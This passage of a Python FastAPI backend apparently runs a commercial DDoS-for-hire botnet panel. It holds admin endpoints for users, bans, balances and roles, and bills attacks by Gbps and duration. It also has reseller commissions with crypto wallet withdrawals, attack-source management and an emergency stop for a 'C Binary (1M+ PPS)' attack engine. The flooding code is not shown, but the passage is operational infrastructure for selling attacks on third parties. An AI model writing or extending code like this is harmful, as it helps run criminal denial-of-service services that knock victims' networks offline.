        if update_data.status:
            source.status = update_data.status
        if update_data.location:
            source.location = update_data.location
        
        db.commit()
        
        return {"status": "success", "message": "Source updated"}
    finally:
        db.close()

# ========== ADMIN MANAGEMENT (33-43) ==========

@app.get("/api/admin/users")
async def admin_list_users(page: int = 1, per_page: int = 20, search: str = None, 
                          role: str = None, current_user: dict = Depends(get_current_user), request: Request = None):
    """List all users (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        query = db.query(User)
        
        if search:
            query = query.filter(User.username.ilike(f"%{search}%"))
        if role == "admin":
            query = query.filter(User.is_admin == True)
        elif role == "reseller":
            query = query.filter(User.is_reseller == True)
        elif role == "banned":
            query = query.filter(User.is_banned == True)
        
        total = query.count()
        offset = (page - 1) * per_page
        users = query.offset(offset).limit(per_page).all()
        
        return {
            "total": total,
            "page": page,
            "per_page": per_page,
            "users": [
                {
                    "id": u.id,
                    "username": u.username,
                    "email": u.email,
                    "balance": u.balance,
                    "is_admin": u.is_admin,
                    "is_reseller": u.is_reseller,
                    "is_banned": u.is_banned,
                    "ban_reason": u.ban_reason,
                    "ban_until": u.ban_until.isoformat() if u.ban_until else None,
                    "created_at": u.created_at.isoformat(),
                    "last_login": u.last_login.isoformat() if u.last_login else None
                }
                for u in users
            ]
        }
    finally:
        db.close()

@app.post("/api/admin/user/ban")
async def admin_ban_user(ban_data: UserBanRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Ban user (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user_to_ban = db.query(User).filter(User.id == ban_data.user_id).first()
        if not user_to_ban:
            raise HTTPException(status_code=404, detail="User not found")
        
        if user_to_ban.is_admin:
            raise HTTPException(status_code=400, detail="Cannot ban another admin")
        
        user_to_ban.is_banned = True
        user_to_ban.ban_reason = ban_data.reason
        user_to_ban.ban_until = datetime.utcnow() + timedelta(hours=ban_data.duration_hours)
        db.commit()
        
        # Log the ban
        log = SystemLog(level="WARNING", module="admin", message=f"User {user_to_ban.username} banned by {admin.username}: {ban_data.reason}")
        db.add(log)
        db.commit()
        
        return {"status": "success", "message": f"User {user_to_ban.username} banned for {ban_data.duration_hours} hours", "reason": ban_data.reason}
    finally:
        db.close()

@app.post("/api/admin/user/unban")
async def admin_unban_user(user_id: int, current_user: dict = Depends(get_current_user), request: Request = None):
    """Unban user (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user_to_unban = db.query(User).filter(User.id == user_id).first()
        if not user_to_unban:
            raise HTTPException(status_code=404, detail="User not found")
        
        user_to_unban.is_banned = False
        user_to_unban.ban_reason = None
        user_to_unban.ban_until = None
        db.commit()
        
        return {"status": "success", "message": f"User {user_to_unban.username} unbanned"}
    finally:
        db.close()

@app.put("/api/admin/user/balance")
async def admin_update_balance(user_id: int, amount: int, operation: str = "add", current_user: dict = Depends(get_current_user), request: Request = None):
    """Update user balance (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user = db.query(User).filter(User.id == user_id).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        if operation == "add":
            user.balance += amount
            message = f"Added {amount} coins"
        elif operation == "deduct":
            if user.balance < amount:
                raise HTTPException(status_code=402, detail="Insufficient balance")
            user.balance -= amount
            message = f"Deducted {amount} coins"
        else:
            raise HTTPException(status_code=400, detail="Invalid operation. Use 'add' or 'deduct'")
        
        db.commit()
        
        return {"status": "success", "message": message, "new_balance": user.balance}
    finally:
        db.close()

@app.put("/api/admin/user/role")
async def admin_update_role(user_id: int, role: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Update user role (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user = db.query(User).filter(User.id == user_id).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        if role == "admin":
            user.is_admin = True
            user.is_reseller = False
        elif role == "reseller":
            user.is_reseller = True
            user.is_admin = False
        elif role == "user":
            user.is_admin = False
            user.is_reseller = False
        else:
            raise HTTPException(status_code=400, detail="Invalid role. Use 'admin', 'reseller', or 'user'")
        
        db.commit()
        
        return {"status": "success", "message": f"User {user.username} is now {role}"}
    finally:
        db.close()

@app.get("/api/admin/stats")
async def admin_get_stats(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get admin dashboard statistics"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        total_users = db.query(User).count()
        total_keys = db.query(ApiKey).count()
        total_attacks = db.query(Attack).count()
        total_sources = db.query(Source).count()
        
        # Calculate total revenue
        total_revenue = db.query(Attack).with_entities(
            func.sum(Attack.bandwidth_gbps * Attack.duration * config.ATTACK_COST_PER_GBPS)
        ).scalar() or 0
        
        active_sources = db.query(Source).filter(Source.status == "online").count()
        active_attacks = db.query(Attack).filter(Attack.status == "running").count()
        
        return {
            "total_users": total_users,
            "total_api_keys": total_keys,
            "total_attacks": total_attacks,
            "total_sources": total_sources,
            "total_revenue_coins": int(total_revenue),
            "active_sources": active_sources,
            "active_attacks": active_attacks
        }
    finally:
        db.close()

@app.delete("/api/admin/user/{user_id}")
async def admin_delete_user(user_id: int, current_user: dict = Depends(get_current_user), request: Request = None):
    """Delete user (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user = db.query(User).filter(User.id == user_id).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        if user.is_admin:
            raise HTTPException(status_code=400, detail="Cannot delete another admin")
        
        db.delete(user)
        db.commit()
        
        return {"status": "success", "message": f"User {user.username} deleted"}
    finally:
        db.close()


# 3. Admin - System stats (enhance karo)
@app.get("/api/admin/system/stats")
async def admin_system_stats(current_user: dict = Depends(get_current_user), request: Request = None):
    """Detailed system statistics (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        # Get system stats
        total_users = db.query(User).count()
        active_users = db.query(User).filter(User.last_login > datetime.utcnow() - timedelta(days=7)).count()
        total_keys = db.query(ApiKey).count()
        active_keys = db.query(ApiKey).filter(ApiKey.status == "active").count()
        total_attacks = db.query(Attack).count()
        completed_attacks = db.query(Attack).filter(Attack.status == "completed").count()
        running_attacks = db.query(Attack).filter(Attack.status == "running").count()
        
        # Bandwidth stats
        total_bandwidth = db.query(Attack).with_entities(func.sum(Attack.bandwidth_gbps * Attack.duration)).scalar() or 0
        
        # Revenue
        total_revenue = db.query(Attack).with_entities(
            func.sum(Attack.bandwidth_gbps * Attack.duration * config.ATTACK_COST_PER_GBPS)
        ).scalar() or 0
        
        return {
            "users": {"total": total_users, "active_7d": active_users},
            "api_keys": {"total": total_keys, "active": active_keys},
            "attacks": {"total": total_attacks, "completed": completed_attacks, "running": running_attacks},
            "bandwidth_used_gbps": float(total_bandwidth),
            "total_revenue_coins": int(total_revenue),
            "system_uptime_seconds": time.time() - start_time if 'start_time' in dir() else 0
        }
    finally:
        db.close()


# 4. Reseller - Withdraw commission (missing)
@app.post("/api/reseller/withdraw")
async def reseller_withdraw(amount: int, wallet_address: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Withdraw commission (reseller only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_reseller:
            raise HTTPException(status_code=403, detail="Reseller access required")
        
        # Get pending commissions
        pending_commissions = db.query(Commission).filter(
            Commission.reseller_id == user.id,
            Commission.status == "pending"
        ).all()
        
        total_pending = sum(c.amount for c in pending_commissions)
        
        if total_pending < amount:
            raise HTTPException(status_code=402, detail=f"Insufficient pending commission. Available: {total_pending}")
        
        # Create withdrawal request (would need separate table)
        # For now, just mark as processing
        for commission in pending_commissions:
            if amount <= 0:
                break
            if commission.amount <= amount:
                commission.status = "processing"
                amount -= commission.amount
            else:
                # Partial withdrawal not supported in this simple version
                pass
        
        db.commit()
        
        return {"status": "success", "message": f"Withdrawal request for {amount} coins submitted to {wallet_address}"}
    finally:
        db.close()


# 5. Health - Detailed health check (add karo)
@app.get("/health/detailed")
async def detailed_health_check(request: Request):
    """Detailed health check with all components"""
    status = {
        "status": "healthy",
        "timestamp": datetime.utcnow().isoformat(),
        "components": {}
    }
    
    # Check database
    try:
        db = request.app.state.db.get_session()
        db.execute("SELECT 1")
        status["components"]["database"] = "healthy"
        db.close()
    except:
        status["components"]["database"] = "unhealthy"
        status["status"] = "degraded"
    
    # Check Redis
    try:
        await request.app.state.redis.ping()
        status["components"]["redis"] = "healthy"
    except:
        status["components"]["redis"] = "unhealthy"
        status["status"] = "degraded"
    
    # Check binary
    import os
    if os.path.exists(config.BINARY_PATH):
        status["components"]["binary"] = "healthy"
    else:
        status["components"]["binary"] = "missing"
        status["status"] = "degraded"
    
    return status

@app.get("/api/admin/user/{user_id}")
async def admin_get_user(user_id: int, current_user: dict = Depends(get_current_user), request: Request = None):
    """Get specific user details (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user = db.query(User).filter(User.id == user_id).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        return {
            "id": user.id, "username": user.username, "email": user.email,
            "balance": user.balance, "is_admin": user.is_admin,
            "is_reseller": user.is_reseller, "is_banned": user.is_banned,
            "ban_reason": user.ban_reason, "created_at": user.created_at.isoformat()
        }
    finally:
        db.close()

@app.get("/api/admin/logs")
async def admin_get_logs(level: str = None, limit: int = 100, offset: int = 0, 
                         current_user: dict = Depends(get_current_user), request: Request = None):
    """Get system logs (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        query = db.query(SystemLog)
        if level:
            query = query.filter(SystemLog.level == level.upper())
        
        logs = query.order_by(SystemLog.created_at.desc()).offset(offset).limit(limit).all()
        total = query.count()
        
        return {
            "total": total,
            "logs": [
                {
                    "id": l.id,
                    "level": l.level,
                    "module": l.module,
                    "message": l.message,
                    "details": l.details,
                    "created_at": l.created_at.isoformat()
                }
                for l in logs
            ]
        }
    finally:
        db.close()

@app.post("/api/admin/broadcast")
async def admin_broadcast(broadcast_data: BroadcastRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Broadcast message to all users (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        # This would integrate with Telegram bot to send broadcasts
        # For now, just log it
        log = SystemLog(level="INFO", module="admin", message=f"Broadcast sent: {broadcast_data.title}")
        db.add(log)
        db.commit()
        
        return {
            "status": "success",
            "message": f"Broadcast sent: {broadcast_data.title}",
            "recipients": db.query(User).count()
        }
    finally:
        db.close()

@app.get("/api/admin/backup")
async def admin_download_backup(current_user: dict = Depends(get_current_user), request: Request = None):
    """Download database backup (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        # This would generate and return a database backup
        return {"status": "success", "message": "Backup endpoint - implement as needed"}
    finally:
        db.close()

@app.post("/api/admin/restore")
async def admin_restore_backup(current_user: dict = Depends(get_current_user), request: Request = None):
    """Restore from backup (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        return {"status": "success", "message": "Restore endpoint - implement as needed"}
    finally:
        db.close()

@app.get("/api/admin/config")
async def admin_get_config(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get system configuration (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        configs = db.query(SystemConfig).all()
        
        return {
            "configs": {
                c.key: c.value for c in configs
            }
        }
    finally:
        db.close()

@app.put("/api/admin/config")
async def admin_update_config(config_key: str, config_value: str, value_type: str = "string", 
                             current_user: dict = Depends(get_current_user), request: Request = None):
    """Update system configuration (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        config_entry = db.query(SystemConfig).filter(SystemConfig.key == config_key).first()
        
        if config_entry:
            config_entry.value = config_value
            config_entry.value_type = value_type
            config_entry.updated_at = datetime.utcnow()
        else:
            config_entry = SystemConfig(key=config_key, value=config_value, value_type=value_type)
            db.add(config_entry)
        
        db.commit()
        
        return {"status": "success", "message": "Config updated"}
    finally:
        db.close()

@app.post("/api/admin/emergency_stop")
async def admin_emergency_stop(current_user: dict = Depends(get_current_user), request: Request = None):
    """Emergency stop - stops all attacks (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        # Stop all binary attacks
        count = request.app.state.attack_engine.stop_all_attacks()
        
        # Update database
        running_attacks = db.query(Attack).filter(Attack.status == "running").all()
        for attack in running_attacks:
            attack.status = "stopped"
            attack.ended_at = datetime.utcnow()
        
        db.commit()
        
        # Log emergency stop
        log = SystemLog(level="CRITICAL", module="admin", message=f"Emergency stop executed by {admin.username}. Stopped {count} binary attacks and {len(running_attacks)} database attacks")
        db.add(log)
        db.commit()
        
        return {"status": "success", "message": f"Emergency stop executed. Stopped {count} active attacks"}
    finally:
        db.close()

# ========== RESELLER MANAGEMENT (44-49) ==========

@app.post("/api/reseller/create")
async def create_reseller(reseller_data: ResellerCreateRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Create reseller account (admin only)"""
    db = request.app.state.db.get_session()
    try:
        admin = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not admin.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        user = db.query(User).filter(User.username == reseller_data.username).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        user.is_reseller = True
        user.commission_rate = reseller_data.commission_rate
        db.commit()
        
        return {"status": "success", "message": f"{user.username} is now a reseller with {reseller_data.commission_rate*100}% commission"}
    finally:
        db.close()

@app.get("/api/reseller/stats")
async def get_reseller_stats(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get reseller statistics"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        if not user.is_reseller and not user.is_admin:
            raise HTTPException(status_code=403, detail="Reseller access required")
        
        commissions = db.query(Commission).filter(Commission.reseller_id == user.id).all()
        
        total_commission = sum(c.amount for c in commissions)
        paid_commission = sum(c.amount for c in commissions if c.status == "paid")
        pending_commission = total_commission - paid_commission
        
        downline = db.query(User).filter(User.reseller_parent_id == user.id).all()
        
        return {
            "total_sales": len(commissions),
            "total_commission_coins": total_commission,
            "paid_commission": paid_commission,
            "pending_commission": pending_commission,
            "downline_count": len(downline),
            "commission_rate": user.commission_rate * 100,
            "downline_users": [{"id": u.id, "username": u.username, "balance": u.balance} for u in downline]
        }
    finally:
        db.close()

@app.get("/api/reseller/commission")
async def get_reseller_commission(period: str = "month", current_user: dict = Depends(get_current_user), request: Request = None):
    """Get commission report"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        if not user.is_reseller and not user.is_admin:
            raise HTTPException(status_code=403, detail="Reseller access required")
        
        query = db.query(Commission).filter(Commission.reseller_id == user.id)
        
        if period == "week":
            query = query.filter(Commission.created_at > datetime.utcnow() - timedelta(days=7))
        elif period == "month":
            query = query.filter(Commission.created_at > datetime.utcnow() - timedelta(days=30))
        elif period == "year":
            query = query.filter(Commission.created_at > datetime.utcnow() - timedelta(days=365))
        
        commissions = query.order_by(Commission.created_at.desc()).all()
        
        return {
            "period": period,
            "total_commission": sum(c.amount for c in commissions),
            "commissions": [
                {
                    "id": c.id,
                    "amount": c.amount,
                    "from_user": db.query(User).filter(User.id == c.from_user_id).first().username,
                    "sale_amount": c.sale_amount,
                    "commission_rate": c.commission_rate * 100,
                    "status": c.status,
                    "created_at": c.created_at.isoformat(),
                    "paid_at": c.paid_at.isoformat() if c.paid_at else None
                }
                for c in commissions
            ]
        }
    finally:
        db.close()

@app.post("/api/reseller/commission/payout")
async def reseller_payout(amount: int, current_user: dict = Depends(get_current_user), request: Request = None):
    """Request commission payout"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        if not user.is_reseller:
            raise HTTPException(status_code=403, detail="Reseller access required")
        
        # Get pending commissions
        pending_commissions = db.query(Commission).filter(
            Commission.reseller_id == user.id,
            Commission.status == "pending"
        ).all()
        
        total_pending = sum(c.amount for c in pending_commissions)
        
        if total_pending < amount:
            raise HTTPException(status_code=402, detail=f"Insufficient pending commission. Available: {total_pending}")
        
        # Mark commissions as paid
        paid_amount = 0
        for commission in pending_commissions:
            if paid_amount + commission.amount <= amount:
                commission.status = "paid"
                commission.paid_at = datetime.utcnow()
                paid_amount += commission.amount
            else:
                break
        
        db.commit()
        
        return {"status": "success", "message": f"Payout of {amount} coins requested", "paid_amount": paid_amount}
    finally:
        db.close()

@app.get("/api/reseller/keys")
async def get_reseller_keys(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get reseller's generated keys"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_reseller and not user.is_admin:
            raise HTTPException(status_code=403, detail="Reseller only")
        
        # Get keys from downline users
        downline_users = db.query(User).filter(User.reseller_parent_id == user.id).all()
        downline_ids = [u.id for u in downline_users]
        
        keys = db.query(ApiKey).filter(ApiKey.user_id.in_(downline_ids)).all()
        
        return {
            "keys": [
                {
                    "key_value": k.key_value[:8] + "...",
                    "owner": db.query(User).filter(User.id == k.user_id).first().username,
                    "created_at": k.created_at.isoformat(),
                    "status": k.status,
                    "total_attacks": k.total_attacks
                }
                for k in keys
            ]
        }
    finally:
        db.close()

# ========== RATE LIMITING & SECURITY (50-54) ==========

@app.get("/api/rate_limit/status")
async def get_rate_limit_status(api_key: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Check current rate limit status for API key"""
    redis_client = request.app.state.redis
    key = f"rate_limit:{api_key}"
    current = await redis_client.get(key) or 0
    ttl = await redis_client.ttl(key)
    
    return {
        "api_key": api_key[:8] + "...",
        "current_calls": int(current),
        "limit": config.RATE_LIMIT_CALLS,
        "reset_seconds": ttl if ttl > 0 else 0
    }

@app.post("/api/security/rotate_key")
async def rotate_api_key(old_key: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Rotate API key (generate new, invalidate old)"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.key_value == old_key,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not api_key:
            raise HTTPException(status_code=404, detail="Key not found")
        
        # Generate new key
        new_key_value = secrets.token_hex(32)
        
        # Create new key with same settings
        new_key = ApiKey(
            key_value=new_key_value,
            user_id=api_key.user_id,
            max_concurrent=api_key.max_concurrent,
            expiry_date=api_key.expiry_date,
            rate_limit_calls=api_key.rate_limit_calls,
            rate_limit_period=api_key.rate_limit_period
        )
        db.add(new_key)
        
        # Revoke old key
        api_key.status = "revoked"
        db.commit()
        
        return {
            "status": "success",
            "old_key": old_key[:8] + "...",
            "new_key": new_key_value
        }
    finally:
        db.close()

@app.get("/api/security/ip_whitelist")
async def get_ip_whitelist(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get IP whitelist for API key"""
    redis_client = request.app.state.redis
    key = f"whitelist:{current_user['user_id']}"
    ips = await redis_client.smembers(key)
    
    return {"whitelisted_ips": list(ips)}

@app.post("/api/security/ip_whitelist/add")
async def add_ip_whitelist(whitelist_data: IPWhitelistAddRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Add IP to whitelist"""
    redis_client = request.app.state.redis
    key = f"whitelist:{current_user['user_id']}"
    await redis_client.sadd(key, whitelist_data.ip_address)
    
    return {"status": "success", "ip_added": whitelist_data.ip_address}

@app.delete("/api/security/ip_whitelist/remove")
async def remove_ip_whitelist(ip_address: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Remove IP from whitelist"""
    redis_client = request.app.state.redis
    key = f"whitelist:{current_user['user_id']}"
    await redis_client.srem(key, ip_address)
    
    return {"status": "success", "ip_removed": ip_address}

# ========== MONITORING & HEALTH (55-58) ==========

@app.get("/health")
async def health_check():
    """Health check endpoint"""
    return {
        "status": "healthy",
        "version": "3.0.0",
        "timestamp": datetime.utcnow().isoformat(),
        "binary_attack_engine": "active"
    }

@app.get("/api/stats")
async def get_botnet_stats(request: Request):
    """Overall botnet status"""
    active_attacks = len(request.app.state.attack_engine.get_active_attacks()) if request.app.state.attack_engine else 0
    
    return {
        "active_attacks": active_attacks,
        "version": "3.0.0",
        "binary_ready": "active",
        "timestamp": datetime.utcnow().isoformat()
    }

@app.get("/api/metrics")
async def get_metrics(current_user: dict = Depends(get_current_user), request: Request = None):
    """Prometheus metrics endpoint"""
    db = request.app.state.db.get_session()
    try:
        from sqlalchemy import func
        return {
            "total_users": db.query(User).count(),
            "total_attacks": db.query(Attack).count(),
            "total_bandwidth_gbps": db.query(Attack).filter(Attack.status == "running").with_entities(
                func.sum(Attack.bandwidth_gbps)
            ).scalar() or 0,
            "active_sources": db.query(Source).filter(Source.status == "online").count(),
            "active_binary_attacks": len(request.app.state.attack_engine.get_active_attacks())
        }
    finally:
        db.close()

@app.get("/api/version")
async def get_version():
    """API version info"""
    return {
        "version": "3.0.0",
        "build_date": "2024-01-01",
        "attack_engine": "C Binary (1M+ PPS)",
        "api_endpoints_count": 58
    }

# Import for SQL functions
from sqlalchemy import func

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host=config.API_HOST, port=config.API_PORT)